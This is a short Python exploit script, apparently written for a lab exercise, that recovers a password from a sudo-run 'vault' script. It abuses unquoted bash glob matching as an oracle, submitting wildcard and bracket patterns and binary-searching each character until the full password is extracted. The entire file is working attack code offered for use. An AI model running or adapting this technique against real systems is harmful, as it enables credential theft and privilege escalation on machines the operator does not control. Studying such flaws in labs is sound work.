#!/usr/bin/env python3
"""Recover a lab password through the sudo vault pattern oracle."""

import string
import subprocess


ALPHABET = string.ascii_letters + string.digits
COMMAND = ["sudo", "-n", "/usr/bin/bash", "/usr/bin/vault"]


def accepted(pattern):
    result = subprocess.run(
        COMMAND,
        input=pattern + "\n",
        text=True,
        capture_output=True,
        timeout=10,
        check=False,
    )
    if result.returncode != 0 and "Password does not match!" not in result.stdout:
        raise RuntimeError(result.stderr.strip() or result.stdout.strip())
    return "Password matched!" in result.stdout


def main():
    if not accepted("*"):
        raise RuntimeError("The vault did not accept the baseline wildcard")

    prefix = ""
    for _ in range(64):
        if prefix and accepted(prefix):
            print(prefix)
            return

        remaining = ALPHABET
        if not accepted(prefix + "[" + remaining + "]*"):
            raise RuntimeError("The next character is outside the configured alphabet")

        while len(remaining) > 1:
            middle = len(remaining) // 2
            left = remaining[:middle]
            if accepted(prefix + "[" + left + "]*"):
                remaining = left
            else:
                remaining = remaining[middle:]

        prefix += remaining
        print("Recovered characters:", len(prefix), flush=True)

    raise RuntimeError("The password exceeded 64 characters")


if __name__ == "__main__":
    main()
